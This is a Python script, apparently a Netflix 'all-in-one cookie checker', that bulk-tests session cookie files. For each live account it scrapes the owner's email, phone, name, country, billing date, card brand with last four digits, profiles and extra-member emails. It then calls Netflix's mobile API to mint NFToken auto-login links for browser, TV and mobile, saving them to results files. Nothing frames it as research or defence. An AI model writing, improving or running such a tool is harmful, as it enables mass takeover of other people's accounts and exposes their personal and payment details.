#!/usr/bin/env python3
"""
Netflix All-in-One Checker & Link Generator (run.py)
-----------------------------------------------------
Step 1: Check Active / Dead status
Step 2: Extract & display complete Account Info (plan, billing, profiles, slots)
Step 3: Generate Auto-Login Links (PC, TV, Mobile) with expiration
"""

import os
import sys
import json
import re
import ssl
import html
import shutil
import warnings
import urllib.request
import urllib.error
import urllib.parse
import time
import threading
from concurrent.futures import FIRST_COMPLETED, ThreadPoolExecutor, wait
from contextlib import contextmanager
from datetime import datetime
from typing import Dict, Any, List, Tuple, Optional

# Optional rich support (for dots12 loader like youtube-downloader)
try:
    from rich.console import Console
    HAS_RICH = True
    RICH_CONSOLE = Console()
except ImportError:
    HAS_RICH = False
    RICH_CONSOLE = None

# Optional requests support with warning suppression
try:
    import requests
    from requests.adapters import HTTPAdapter
    from urllib3.exceptions import InsecureRequestWarning
    warnings.simplefilter("ignore", InsecureRequestWarning)
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False

_thread_local = threading.local()


def _get_netflix_session(pool_size: int = 32) -> "requests.Session":
    s = getattr(_thread_local, "nf_session", None)
    if s is None:
        s = requests.Session()
        adapter = HTTPAdapter(pool_connections=pool_size, pool_maxsize=pool_size)
        s.mount("https://", adapter)
        s.mount("http://", adapter)
        s.headers.update(BROWSER_HEADERS)
        _thread_local.nf_session = s
    s.cookies.clear()
    return s


def _get_ftl_session(pool_size: int = 32) -> "requests.Session":
    s = getattr(_thread_local, "ftl_session", None)
    if s is None:
        s = requests.Session()
        adapter = HTTPAdapter(pool_connections=pool_size, pool_maxsize=pool_size)
        s.mount("https://", adapter)
        s.mount("http://", adapter)
        s.verify = False
        _thread_local.ftl_session = s
    return s

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
RESULTS_DIR = os.path.join(SCRIPT_DIR, "results")
ALIVE_FILE = os.path.join(RESULTS_DIR, "alive.txt")
DEAD_FILE = os.path.join(RESULTS_DIR, "dead.txt")
LINKS_FILE = os.path.join(RESULTS_DIR, "links.txt")

COUNTRY_NAMES = {
    "AE": "United Arab Emirates", "SA": "Saudi Arabia", "QA": "Qatar",
    "KW": "Kuwait", "BH": "Bahrain", "OM": "Oman", "JO": "Jordan",
    "LB": "Lebanon", "IL": "Israel", "EG": "Egypt", "MA": "Morocco",
    "US": "United States", "CA": "Canada", "GB": "United Kingdom",
    "AU": "Australia", "DE": "Germany", "FR": "France", "ES": "Spain",
    "IT": "Italy", "BR": "Brazil", "MX": "Mexico", "AR": "Argentina",
    "CL": "Chile", "CO": "Colombia", "PE": "Peru", "PY": "Paraguay",
    "UY": "Uruguay", "IN": "India", "PK": "Pakistan", "TR": "Turkey",
    "ID": "Indonesia", "PH": "Philippines", "VN": "Vietnam", "TH": "Thailand",
    "MY": "Malaysia", "SG": "Singapore", "JP": "Japan", "KR": "South Korea",
    "ZA": "South Africa", "NG": "Nigeria", "EG": "Egypt", "NL": "Netherlands",
    "BE": "Belgium", "SE": "Sweden", "NO": "Norway", "DK": "Denmark",
    "FI": "Finland", "PL": "Poland", "CZ": "Czech Republic", "PT": "Portugal",
    "GR": "Greece", "RO": "Romania", "HU": "Hungary", "UA": "Ukraine",
}

FTL_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"

FTL_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}

FTL_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}

BROWSER_HEADERS = {
    "User-Agent": (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
        "AppleWebKit/537.36 (KHTML, like Gecko) "
        "Chrome/124.0.0.0 Safari/537.36"
    ),
    "Accept-Language": "en-US,en;q=0.9",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "Sec-Ch-Ua": '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
    "Sec-Ch-Ua-Mobile": "?0",
    "Sec-Ch-Ua-Platform": '"Windows"',
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-Site": "none",
    "Sec-Fetch-User": "?1",
    "Upgrade-Insecure-Requests": "1",
}


def clean_utf8(text: str) -> str:
    """Fix mojibake when UTF-8 bytes were misdecoded as latin1."""
    if not text:
        return text
    try:
        return text.encode("latin1").decode("utf-8")
    except Exception:
        return text


def parse_cookies(content: str) -> Dict[str, str]:
    """Parses Netscape, JSON, Header, or key=value cookies from string."""
    cookies: Dict[str, str] = {}
    content = content.strip()

    # JSON export format
    if content.startswith("[") or content.startswith("{"):
        try:
            data = json.loads(content)
            if isinstance(data, list):
                for item in data:
                    if isinstance(item, dict) and "name" in item and "value" in item:
                        cookies[item["name"]] = str(item["value"])
            elif isinstance(data, dict):
                if "cookies" in data and isinstance(data["cookies"], list):
                    for item in data["cookies"]:
                        if isinstance(item, dict) and "name" in item and "value" in item:
                            cookies[item["name"]] = str(item["value"])
                else:
                    for k, v in data.items():
                        cookies[k] = str(v)
            if cookies:
                return cookies
        except Exception:
            pass

    # Netscape and line-by-line format
    for line in content.splitlines():
        line = line.strip()
        if not line:
            continue
        if line.startswith("#HttpOnly_"):
            line = line[len("#HttpOnly_"):]
        elif line.startswith("#"):
            continue

        parts = line.split("\t")
        if len(parts) >= 7:
            cookies[parts[5]] = parts[6]
            continue

        for sub in line.split(";"):
            if "=" in sub:
                k, v = sub.split("=", 1)
                k_clean, v_clean = k.strip(), v.strip()
                if k_clean and v_clean:
                    cookies[k_clean] = v_clean

    return cookies


def get_all_cookie_files() -> Tuple[List[str], str]:
    """
    Discovers all .txt cookie files:
    1. Custom path if provided via CLI argument (file or directory).
    2. 'cookies/' subfolder inside script folder (priority).
    3. Root script folder.
    Returns (list_of_file_paths, source_folder_description).
    """
    if len(sys.argv) > 1 and os.path.exists(sys.argv[1]):
        arg_path = os.path.abspath(sys.argv[1])
        if os.path.isfile(arg_path):
            return [arg_path], os.path.dirname(arg_path)
        elif os.path.isdir(arg_path):
            files = [
                os.path.join(arg_path, f)
                for f in sorted(os.listdir(arg_path))
                if f.lower().endswith(".txt") and os.path.isfile(os.path.join(arg_path, f))
            ]
            return files, arg_path

    cwd = os.getcwd()
    search_bases = [cwd] if os.path.abspath(cwd) != os.path.abspath(SCRIPT_DIR) else []
    search_bases.append(SCRIPT_DIR)

    for base in search_bases:
        cookies_sub = os.path.join(base, "cookies")
        found_files: List[str] = []
        source_desc = base

        # Priority 1: Check cookies/ subfolder if it exists
        if os.path.isdir(cookies_sub):
            sub_files = [
                os.path.join(cookies_sub, f)
                for f in sorted(os.listdir(cookies_sub))
                if f.lower().endswith(".txt") and os.path.isfile(os.path.join(cookies_sub, f))
            ]
            if sub_files:
                found_files.extend(sub_files)
                source_desc = f"{cookies_sub} (and root folder)"

        # Priority 2: Also check base folder
        root_files = [
            os.path.join(base, f)
            for f in sorted(os.listdir(base))
            if f.lower().endswith(".txt")
            and os.path.isfile(os.path.join(base, f))
            and os.path.join(base, f) not in found_files
        ]
        found_files.extend(root_files)

        if os.path.isdir(cookies_sub) and not root_files and found_files:
            source_desc = cookies_sub

        if found_files:
            return found_files, source_desc

    return [], os.path.join(cwd, "cookies") if os.path.isdir(os.path.join(cwd, "cookies")) else SCRIPT_DIR


def read_cookie_file(cookie_path: str) -> Dict[str, str]:
    """Reads and parses cookies from a specific file."""
    with open(cookie_path, "r", encoding="utf-8-sig", errors="ignore") as f:
        content = f.read()
    return parse_cookies(content)


# =====================================================================
# STEP 1: CHECK ACTIVE / DEAD
# =====================================================================
def step1_check_status(cookies: Dict[str, str], max_retries: int = 2) -> Tuple[bool, str, str]:
    """
    Checks if the cookie session is ACTIVE or DEAD.
    Retries automatically on network or DNS glitches before reporting failure.
    Returns: (is_active, status_message, html_text)
    """
    if "NetflixId" not in cookies and "SecureNetflixId" not in cookies:
        return False, "DEAD (Missing NetflixId / SecureNetflixId)", ""

    cookie_hdr = "; ".join(f"{k}={v}" for k, v in cookies.items())
    account_url = "https://www.netflix.com/youraccount"

    for attempt in range(1, max_retries + 1):
        if HAS_REQUESTS:
            s = _get_netflix_session()
            for k, v in cookies.items():
                s.cookies.set(k, v, domain=".netflix.com")
            try:
                r = s.get(account_url, allow_redirects=False, timeout=(4.0, 12.0))
                hops = 0
                while r.status_code in (301, 302, 303, 307, 308) and hops < 4:
                    loc = r.headers.get("Location", "")
                    if "login" in loc.lower():
                        return False, f"DEAD (Redirected to login: {loc})", ""
                    next_url = urllib.parse.urljoin(str(r.url), loc)
                    r = s.get(next_url, allow_redirects=False, timeout=(4.0, 12.0))
                    hops += 1
                final_url = str(r.url).lower()
                if "login" in final_url or r.status_code in (401, 403):
                    return False, f"DEAD (Redirected to login: {r.url})", ""
                if "CURRENT_MEMBER" in r.text or "netflix.reactContext" in r.text:
                    return True, "ACTIVE (CURRENT_MEMBER)", r.text
                return True, "ACTIVE", r.text
            except Exception as e:
                err_str = str(e)
                is_dns = "NameResolutionError" in err_str or "getaddrinfo failed" in err_str or "Errno 11001" in err_str
                if attempt < max_retries:
                    time.sleep(0.2)
                    continue
                if is_dns:
                    return False, "DEAD (DNS/Network resolution failure for www.netflix.com - check internet/DNS)", ""
                return False, f"DEAD (Connection error: {e})", ""
        else:
            ctx = ssl.create_default_context()
            cj = urllib.request.HTTPCookieProcessor()
            opener = urllib.request.build_opener(cj, urllib.request.HTTPSHandler(context=ctx))
            hdrs = dict(BROWSER_HEADERS)
            hdrs["Cookie"] = cookie_hdr
            req = urllib.request.Request(account_url, headers=hdrs)
            try:
                with opener.open(req, timeout=15) as r:
                    final_url = r.geturl().lower()
                    if "login" in final_url or r.getcode() in (401, 403):
                        return False, f"DEAD (Redirected to login: {r.geturl()})", ""
                    html_text = r.read().decode("utf-8", errors="replace")
                    if "CURRENT_MEMBER" in html_text or "netflix.reactContext" in html_text:
                        return True, "ACTIVE (CURRENT_MEMBER)", html_text
                    return True, "ACTIVE", html_text
            except urllib.error.HTTPError as e:
                return False, f"DEAD (HTTP {e.code})", ""
            except Exception as e:
                err_str = str(e)
                is_dns = "getaddrinfo failed" in err_str or "11001" in err_str
                if attempt < max_retries:
                    time.sleep(2)
                    continue
                if is_dns:
                    return False, "DEAD (DNS/Network resolution failure for www.netflix.com - check internet/DNS)", ""
                return False, f"DEAD (Connection error: {e})", ""

    return False, "DEAD (Max retries exceeded)", ""


# =====================================================================
# STEP 2: PARSE ACCOUNT INFORMATION
# =====================================================================
def safe_get(obj: Any, *keys: str, default: Any = None) -> Any:
    """Traverse nested dicts safely without raising AttributeError on None values."""
    curr = obj
    for k in keys:
        if not isinstance(curr, dict):
            return default
        curr = curr.get(k)
        if curr is None:
            return default
    return curr


def step2_extract_info(html_text: str) -> Dict[str, Any]:
    """Extracts all account details, plan, billing, household, and profiles."""
    data: Dict[str, Any] = {
        "email": "N/A",
        "phone": "N/A",
        "name": "N/A",
        "country": "N/A",
        "member_since": "N/A",
        "membership_status": "Active",
        "plan_name": "N/A",
        "quality": "N/A",
        "max_streams": "N/A",
        "billing_date": "N/A",
        "payment_methods": [],
        "extra_members_used": 0,
        "extra_members_max": 0,
        "extra_slots": [],
        "profiles": [],
    }

    models: Dict[str, Any] = {}
    gql_data: Dict[str, Any] = {}

    m_ctx = re.search(r"netflix\.reactContext\s*=\s*(.*?);\s*(?:</script>|\n)", html_text, re.DOTALL)
    if m_ctx:
        raw_ctx = m_ctx.group(1)
        raw_ctx = re.sub(r"\\x([0-9a-fA-F]{2})", lambda m: chr(int(m.group(1), 16)), raw_ctx)
        try:
            parsed = json.loads(raw_ctx)
            if isinstance(parsed, dict):
                models = parsed.get("models") or {}
        except Exception:
            pass

    m_gql = re.search(r"netflix\.reactContext\.models\.graphql\s*=\s*JSON\.parse\(\x27(.*?)\x27\);", html_text, re.DOTALL)
    if m_gql:
        try:
            raw_gql = m_gql.group(1).encode("utf-8").decode("unicode_escape")
            parsed_gql = json.loads(raw_gql)
            if isinstance(parsed_gql, dict):
                gql_data = parsed_gql.get("data") or {}
        except Exception:
            pass

    rq = gql_data.get("ROOT_QUERY") or {}
    growth_account = next((v for k, v in rq.items() if "growthAccount" in k and isinstance(v, dict)), {})

    user_info = safe_get(models, "userInfo", "data", default={})
    account_info = safe_get(models, "accountInfo", "data", default={})

    # Email
    email = (
        user_info.get("emailAddress")
        or account_info.get("emailAddress")
        or account_info.get("profileEmailAddress")
    )
    if email:
        data["email"] = email

    # Phone (null-safe traversal)
    phone = (
        safe_get(growth_account, "growthLocalizablePhoneNumber", "rawPhoneNumber", "phoneNumberDigits", "value")
        or account_info.get("phoneNumber")
    )
    if phone:
        data["phone"] = phone

    # Name
    data["name"] = clean_utf8(user_info.get("name") or account_info.get("displayName") or "N/A")

    # Country
    cc = (
        safe_get(growth_account, "countryOfSignUp", "code")
        or user_info.get("countryOfSignup")
        or account_info.get("country")
        or "N/A"
    )
    data["country"] = f"{COUNTRY_NAMES[cc]} ({cc})" if cc in COUNTRY_NAMES else cc

    # Membership status
    status = growth_account.get("membershipStatus") or user_info.get("membershipStatus")
    hold_meta = growth_account.get("growthHoldMetadata")
    on_hold = hold_meta.get("isUserOnHold", False) if isinstance(hold_meta, dict) else False
    if status == "CURRENT_MEMBER":
        data["membership_status"] = "Active (CURRENT_MEMBER)" + (" [ON HOLD]" if on_hold else "")
    elif status:
        data["membership_status"] = status

    # Member since
    since = growth_account.get("memberSince") or user_info.get("memberSince")
    if since:
        data["member_since"] = str(since).split("T")[0]

    # Plan
    plan_obj = safe_get(growth_account, "currentPlan", "plan", default={})
    if isinstance(plan_obj, dict) and plan_obj.get("name"):
        data["plan_name"] = plan_obj["name"]

    max_streams = account_info.get("maxStreams")
    if max_streams:
        data["max_streams"] = f"{max_streams} simultaneous screens"
        if max_streams == 4:
            data["quality"] = "Ultra HD (4K) + HDR, Spatial Audio"
        elif max_streams == 2:
            data["quality"] = "Full HD (1080p)"
        elif max_streams == 1:
            data["quality"] = "Standard HD (720p)"

    # Billing date
    nbd = growth_account.get("nextBillingDate")
    if isinstance(nbd, dict):
        b_date = nbd.get("localDate") or nbd.get("date")
        if b_date:
            data["billing_date"] = str(b_date).split("T")[0]

    # Payment Methods
    pms = growth_account.get("growthPaymentMethods")
    if isinstance(pms, list):
        for pm in pms:
            if isinstance(pm, dict):
                brand = safe_get(pm, "paymentOptionLogo", "paymentOptionLogo", default="Card") or "Card"
                last4 = pm.get("displayText", "")
                data["payment_methods"].append(f"{brand} (•••• {last4})")

    # Extra Members (Household Sharing)
    if isinstance(plan_obj, dict):
        features = plan_obj.get("availableFeatures")
        if isinstance(features, list):
            for feat in features:
                if isinstance(feat, dict) and feat.get("type") == "EXTRA_MEMBER":
                    data["extra_members_max"] = feat.get("maxCount", 0)

    slots = growth_account.get("extraMemberSlots")
    if isinstance(slots, list):
        for slot in slots:
            if isinstance(slot, dict):
                slot_acc = slot.get("extraMemberAccountInfo")
                profs = slot_acc.get("profiles") if isinstance(slot_acc, dict) else []
                p_name = clean_utf8(profs[0].get("profileName", "Unknown")) if profs and isinstance(profs[0], dict) else "Unknown"
                em = safe_get(slot_acc, "growthEmail", "email", "value", default="N/A") or "N/A"
                data["extra_slots"].append({
                    "name": p_name,
                    "email": em,
                    "state": slot.get("state", "OCCUPIED") or "OCCUPIED",
                })
        data["extra_members_used"] = len(data["extra_slots"])

    # Profiles
    owner_guid = growth_account.get("ownerGuid") or user_info.get("guid")
    for k, v in gql_data.items():
        if k.startswith("Profile:") and isinstance(v, dict):
            pname = clean_utf8(v.get("name", "Unknown"))
            guid = v.get("guid")
            is_owner = (guid == owner_guid) if (guid and owner_guid) else False
            is_kids = bool(v.get("isKids", False))
            mat_rating = v.get("maturityRating")
            labels = mat_rating.get("labels", []) if isinstance(mat_rating, dict) else []
            maturity = labels[0] if labels else "Standard"
            is_locked = bool(v.get("isProfileCreationLocked", False))
            data["profiles"].append({
                "name": pname,
                "is_owner": is_owner,
                "is_kids": is_kids,
                "is_locked": is_locked,
                "maturity": maturity,
            })

    data["profiles"].sort(key=lambda p: (not p["is_owner"], p["name"]))
    return data


# =====================================================================
# STEP 3: GENERATE AUTO-LOGIN LINKS (NFTOKEN)
# =====================================================================
def step3_generate_links(cookies: Dict[str, str]) -> Tuple[Dict[str, str], str]:
    """
    Generates PC, TV, and Mobile auto-login links via Netflix FTL API.
    Returns: (links_dict, formatted_expiry)
    """
    netflix_id = cookies.get("NetflixId")
    if not netflix_id:
        raise ValueError("Missing 'NetflixId' cookie required for link generation.")

    secure_id = cookies.get("SecureNetflixId", "")
    cookie_str = f"NetflixId={netflix_id}"
    if secure_id:
        cookie_str += f"; SecureNetflixId={secure_id}"
    if "nfvdid" in cookies:
        cookie_str += f"; nfvdid={cookies['nfvdid']}"

    headers = dict(FTL_HEADERS)
    headers["Cookie"] = cookie_str

    query_str = urllib.parse.urlencode(FTL_QUERY_PARAMS)
    full_url = f"{FTL_API_URL}?{query_str}"

    if HAS_REQUESTS:
        ftl_s = _get_ftl_session()
        resp = ftl_s.get(full_url, headers=headers, timeout=(4.0, 15.0))
        resp.raise_for_status()
        data = resp.json()
    else:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        req = urllib.request.Request(full_url, headers=headers)
        with urllib.request.urlopen(req, context=ctx, timeout=25) as r:
            data = json.loads(r.read().decode("utf-8", errors="replace"))

    token_data = (
        (((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default")
        or {}
    )
    token = token_data.get("token")
    expires = token_data.get("expires")

    if not token:
        raise ValueError("Netflix FTL API did not return an NFToken.")

    if isinstance(expires, int) and len(str(expires)) == 13:
        expires //= 1000

    expiry_str = datetime.fromtimestamp(expires).strftime("%Y-%m-%d %H:%M:%S") if expires else "Unknown"

    links = {
        "PC / Browser": f"https://www.netflix.com/browse?nftoken={token}",
        "Smart TV": f"https://www.netflix.com/tv2?nftoken={token}",
        "Mobile App": f"https://www.netflix.com/unsupported?nftoken={token}",
    }
    return links, expiry_str


# =====================================================================
# MAIN PIPELINE
# =====================================================================
# =====================================================================
# TERMINAL UI HELPERS (COLORS, BANNER, SCANNER, BOXES)
# =====================================================================
if os.name == "nt":
    os.system("")

ANSI_RE = re.compile(r"\x1b\[[0-9;]*m")

RED = "\033[91m"
BOLD_RED = "\033[1;31m"
NETFLIX_RED = "\033[1;38;2;229;9;20m"
DEEP_RED = "\033[1;38;2;178;7;16m"
DARK_RED = "\033[1;38;2;138;6;12m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
BLUE = "\033[94m"
MAGENTA = "\033[95m"
CYAN = "\033[96m"
WHITE = "\033[97m"
DIM = "\033[90m"
BOLD = "\033[1m"
RESET = "\033[0m"


@contextmanager
def dots12_loader(status: str):
    """Show a deep-red dots12 spinner (matching youtube-downloader) while work runs."""
    if HAS_RICH and RICH_CONSOLE is not None:
        with RICH_CONSOLE.status(
            f"[bold #B20710]{status}[/]",
            spinner="dots12",
            spinner_style="bold #E50914",
        ):
            yield
        return

    frames = ["⢀", "⢠", "⢰", "⢸", "⢹", "⢻", "⢿", "⣿", "⣷", "⣧", "⣇", "⡇"]
    stop_event = threading.Event()

    def _spin() -> None:
        i = 0
        while not stop_event.is_set():
            frame = frames[i % len(frames)]
            sys.stdout.write(f"\r  {NETFLIX_RED}{frame}{RESET} {DEEP_RED}{status}{RESET}")
            sys.stdout.flush()
            i += 1
            time.sleep(0.08)

    if sys.stdout.isatty():
        t = threading.Thread(target=_spin, daemon=True)
        t.start()
        try:
            yield
        finally:
            stop_event.set()
            t.join()
            sys.stdout.write("\r\033[K")
            sys.stdout.flush()
    else:
        yield


def strip_ansi(text: str) -> str:
    """Remove ANSI escape sequences to measure visible length."""
    return ANSI_RE.sub("", text)


def visible_len(text: str) -> int:
    """Return the printable character length of a string."""
    return len(strip_ansi(text))


def get_box_width() -> int:
    """Compute a safe box width that fits within the current terminal."""
    cols = shutil.get_terminal_size((100, 24)).columns
    return max(54, min(110, cols - 2))


def truncate_plain(text: str, max_len: int) -> str:
    """Truncate plain text to max_len so it never wraps onto a second line."""
    if max_len <= 0:
        return ""
    if len(text) <= max_len:
        return text
    if max_len <= 3:
        return text[:max_len]
    return text[: max_len - 3] + "..."


def format_kv_line(label: str, value: str, inner_width: int, label_width: int = 14, value_color: str = WHITE) -> str:
    """Format a key-value row that fits strictly on a single line inside a box."""
    lbl = f"{label}:".ljust(label_width)
    avail = inner_width - len(lbl)
    safe_val = truncate_plain(str(value), avail)
    return f"{CYAN}{lbl}{RESET}{value_color}{safe_val}{RESET}"


def draw_box(title: str, rows: List[str], border_color: str = CYAN, title_color: str = BOLD + WHITE) -> None:
    """Render a Unicode box with ANSI-aware padding so borders align cleanly."""
    width = get_box_width()
    inner_width = width - 4  # accounting for "│ " and " │"

    title_str = f" {title} " if title else ""
    title_str = truncate_plain(title_str, width - 6)
    top_fill = max(0, width - 3 - len(title_str))
    print(f"{border_color}╭─{RESET}{title_color}{title_str}{RESET}{border_color}{'─' * top_fill}╮{RESET}")

    for row in rows:
        if row == "---":
            print(f"{border_color}├{'─' * (width - 2)}┤{RESET}")
            continue
        vis = visible_len(row)
        if vis > inner_width:
            row = truncate_plain(strip_ansi(row), inner_width)
            vis = len(row)
        pad = " " * (inner_width - vis)
        print(f"{border_color}│{RESET} {row}{pad} {border_color}│{RESET}")

    print(f"{border_color}╰{'─' * (width - 2)}╯{RESET}")


def show_netflix_banner() -> None:
    """Display the uniform Netflix-red NETFLIX ASCII banner."""
    banner = [
        "███╗   ██╗███████╗████████╗███████╗██╗     ██╗██╗  ██╗",
        "████╗  ██║██╔════╝╚══██╔══╝██╔════╝██║     ██║╚██╗██╔╝",
        "██╔██╗ ██║█████╗     ██║   █████╗  ██║     ██║ ╚███╔╝ ",
        "██║╚██╗██║██╔══╝     ██║   ██╔══╝  ██║     ██║ ██╔██╗ ",
        "██║ ╚████║███████╗   ██║   ██║     ███████╗██║██╔╝ ╚██╗",
        "╚═╝  ╚═══╝╚══════╝   ╚═╝   ╚══════╝╚══════╝╚═╝╚═╝   ╚═╝",
    ]
    print()
    for line in banner:
        print(f"  {NETFLIX_RED}{line}{RESET}")
    print(f"  {DIM}All-in-One Cookie Checker & Auto-Login Link Generator{RESET}\n")


def scan_cookies_with_loader() -> Tuple[List[str], str]:
    """Scan for cookie files with an independent dots12 loader (no box)."""
    with dots12_loader("Scanning cookies..."):
        cookie_files, scan_location = get_all_cookie_files()

    total = len(cookie_files)
    if total > 0:
        print(f"  {GREEN}{BOLD}✓{RESET} {BOLD}{total} cookie(s) found{RESET} {DIM}({scan_location}){RESET}\n")
    else:
        print(f"  {YELLOW}{BOLD}!{RESET} {YELLOW}0 cookie(s) found{RESET} {DIM}({scan_location}){RESET}\n")
    return cookie_files, scan_location


def append_to_file(path: str, text: str) -> None:
    """Appends content safely to a file."""
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "a", encoding="utf-8") as f:
        f.write(text)


def _process_cookie_worker(file_path: str) -> Dict[str, Any]:
    """Read, check, extract info, and generate links for one cookie file."""
    filename = os.path.basename(file_path)
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    try:
        cookies = read_cookie_file(file_path)
    except Exception as e:
        return {
            "filename": filename,
            "timestamp": timestamp,
            "kind": "read_error",
            "status_msg": f"DEAD (File read error: {e})",
        }

    is_active, status_msg, html_text = step1_check_status(cookies)
    if not is_active:
        return {
            "filename": filename,
            "timestamp": timestamp,
            "kind": "dead",
            "cookie_count": len(cookies),
            "status_msg": status_msg,
        }

    data = step2_extract_info(html_text)
    links: Optional[Dict[str, str]] = None
    expiry_str = "Unknown"
    link_err: Optional[str] = None
    try:
        links, expiry_str = step3_generate_links(cookies)
    except Exception as e:
        link_err = str(e)

    return {
        "filename": filename,
        "timestamp": timestamp,
        "kind": "active",
        "status_msg": status_msg,
        "data": data,
        "links": links,
        "expiry_str": expiry_str,
        "link_err": link_err,
    }


def main():
    show_netflix_banner()

    # Ensure results directory exists
    os.makedirs(RESULTS_DIR, exist_ok=True)

    # Discover all .txt cookie files with independent dots12 loader
    cookie_files, scan_location = scan_cookies_with_loader()
    total_files = len(cookie_files)

    if not cookie_files:
        draw_box(
            "NO COOKIES FOUND",
            [
                f"{YELLOW}No .txt cookie files found in:{RESET} {WHITE}{scan_location}{RESET}",
                f"{DIM}Place your .txt files in 'cookies/' or beside run.py.{RESET}",
            ],
            border_color=YELLOW,
            title_color=BOLD + YELLOW,
        )
        print()
        return

    setup_rows = [
        format_kv_line("Location", scan_location, get_box_width() - 4, value_color=WHITE),
        format_kv_line("Results Dir", RESULTS_DIR, get_box_width() - 4, value_color=WHITE),
        format_kv_line("Queue", f"{total_files} cookie file(s) ready", get_box_width() - 4, value_color=GREEN),
    ]
    draw_box("SCAN INITIALIZED", setup_rows, border_color=CYAN, title_color=BOLD + CYAN)
    print()

    alive_count = 0
    dead_count = 0
    inner_w = get_box_width() - 4
    workers = min(32, max(1, total_files))
    max_in_flight = workers * 4
    idx = 0

    with ThreadPoolExecutor(max_workers=workers) as executor:
        path_iter = iter(cookie_files)
        in_flight = set()
        for _ in range(min(max_in_flight, total_files)):
            in_flight.add(executor.submit(_process_cookie_worker, next(path_iter)))

        while in_flight:
            done_futs, in_flight = wait(in_flight, return_when=FIRST_COMPLETED)
            for fut in done_futs:
                try:
                    next_path = next(path_iter)
                    in_flight.add(executor.submit(_process_cookie_worker, next_path))
                except StopIteration:
                    pass

                idx += 1
                res = fut.result()
                filename = res["filename"]
                timestamp = res["timestamp"]
                kind = res["kind"]

                if kind == "read_error":
                    err_msg = res["status_msg"]
                    draw_box(
                        f"[{idx}/{total_files}] {filename} — DEAD",
                        [
                            format_kv_line("Status", err_msg, inner_w, value_color=RED),
                            format_kv_line("Checked At", timestamp, inner_w, value_color=DIM),
                        ],
                        border_color=RED,
                        title_color=BOLD + RED,
                    )
                    print()
                    append_to_file(DEAD_FILE, f"[{timestamp}] {filename} -> {err_msg}\n")
                    dead_count += 1
                    continue

                if kind == "dead":
                    status_msg = res["status_msg"]
                    draw_box(
                        f"[{idx}/{total_files}] {filename} — DEAD",
                        [
                            format_kv_line("Cookies", str(res["cookie_count"]), inner_w, value_color=WHITE),
                            format_kv_line("Status", status_msg, inner_w, value_color=NETFLIX_RED),
                            format_kv_line("Checked At", timestamp, inner_w, value_color=DIM),
                        ],
                        border_color=DEEP_RED,
                        title_color=NETFLIX_RED,
                    )
                    print()
                    append_to_file(DEAD_FILE, f"[{timestamp}] {filename} -> {status_msg}\n")
                    dead_count += 1
                    continue

